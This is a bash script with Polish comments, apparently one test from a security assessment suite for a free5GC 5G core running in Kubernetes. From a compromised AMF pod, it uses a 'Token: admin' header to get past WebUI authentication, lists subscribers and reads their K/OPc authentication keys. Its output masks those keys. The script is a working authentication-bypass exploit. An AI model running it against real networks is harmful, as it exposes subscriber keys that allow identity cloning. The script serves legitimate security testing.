#!/usr/bin/env bash
# X3 — WebUI free5GC v3.2.0 (webconsole v1.1.0): nagłówek "Token: admin" = administrator bez JWT.
# Model napastnika: przejęty pod CNF (AMF) woła WebUI w klastrze (webui-service:5000).
# Tylko odczyt (GET). Klucze K/OPc i IMSI maskowane — do pliku trafia wyłącznie prefiks.
# Tryb: --out <katalog>
set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=scripts/lib.sh
source "${SCRIPT_DIR}/../../lib.sh"
parse_out "$@"
need_kubectl
mkdir -p "${OUT}/extra"
OUTFILE="${OUT}/extra/webui-admin-token.txt"
exec > >(tee "$OUTFILE") 2>&1

URL="http://webui-service.${NS}.svc:5000"
SRC="$(nf_pod amf)"
section "X3 — WebUI: 'Token: admin' z przejętego poda ($(date -Is))"
echo "Źródło: ${SRC:-BRAK} (nf=amf)  ->  ${URL}"
[ -z "$SRC" ] && { echo "WERDYKT: SKIP (brak poda AMF)"; exit 0; }

# curl w podzie AMF; zwraca body + kod HTTP w ostatniej linii. Timeout krótki (NetworkPolicy -> 000).
wget_in_pod() {
	pod_exec "$SRC" -- curl -s -m 5 -w '\n%{http_code}' "$@" 2>/dev/null
}
mask() { local s="$1"; [ "${#s}" -gt 4 ] && echo "${s:0:4}****(${#s} zn.)" || echo "****"; }

echo
echo "--- 1) GET /api/subscriber BEZ tokenu ---"
r="$(wget_in_pod "${URL}/api/subscriber")"
echo "HTTP $(echo "$r" | tail -1)"

echo
echo "--- 2) GET /api/subscriber z nagłówkiem 'Token: admin' ---"
r="$(wget_in_pod -H 'Token: admin' "${URL}/api/subscriber")"
code="$(echo "$r" | tail -1)"; body="$(echo "$r" | sed '$d')"
echo "HTTP $code"
subs=""
if [ "$code" = "200" ] && echo "$body" | jq -e 'type=="array"' >/dev/null 2>&1; then
	echo "Abonentów: $(echo "$body" | jq length)"
	subs="$(echo "$body" | jq -r '.[] | "\(.ueId) \(.plmnID)"')"
	echo "$subs" | while read -r ue plmn; do echo "  $(mask "$ue")  PLMN $plmn"; done
fi

echo
echo "--- 3) GET /api/subscriber/<ueId>/<plmn> — dane uwierzytelniające (MASKOWANE) ---"
LEAK=0
if [ -n "$subs" ]; then
	read -r ue plmn <<<"$(echo "$subs" | head -1)"
	r="$(wget_in_pod -H 'Token: admin' "${URL}/api/subscriber/${ue}/${plmn}")"
	code="$(echo "$r" | tail -1)"; body="$(echo "$r" | sed '$d')"
	k="$(echo "$body" | jq -r '.AuthenticationSubscription.permanentKey.permanentKeyValue // empty' 2>/dev/null)"
	opc="$(echo "$body" | jq -r '.AuthenticationSubscription.opc.opcValue // empty' 2>/dev/null)"
	echo "HTTP $code  ueId=$(mask "$ue")"
	echo "  K   (permanentKeyValue) = $( [ -n "$k" ] && mask "$k" || echo brak)"
	echo "  OPc (opcValue)          = $( [ -n "$opc" ] && mask "$opc" || echo brak)"
	[ -n "$k" ] && LEAK=1
else
	echo "Pominięte (brak listy abonentów)."
fi

section "X3 — PODSUMOWANIE"
if [ "$LEAK" -eq 1 ]; then
	echo "WERDYKT: POSSIBLE — z przejętej CNF odczytano klucze K/OPc abonentów przez WebUI bez logowania"
	echo "  (K+OPc wystarczą do sklonowania tożsamości abonenta w sieci). Zapis (PUT/DELETE) też możliwy — nie testujemy."
else
	echo "WERDYKT: BLOCKED — WebUI nieosiągalne z poda AMF albo odmówiło dostępu"
fi
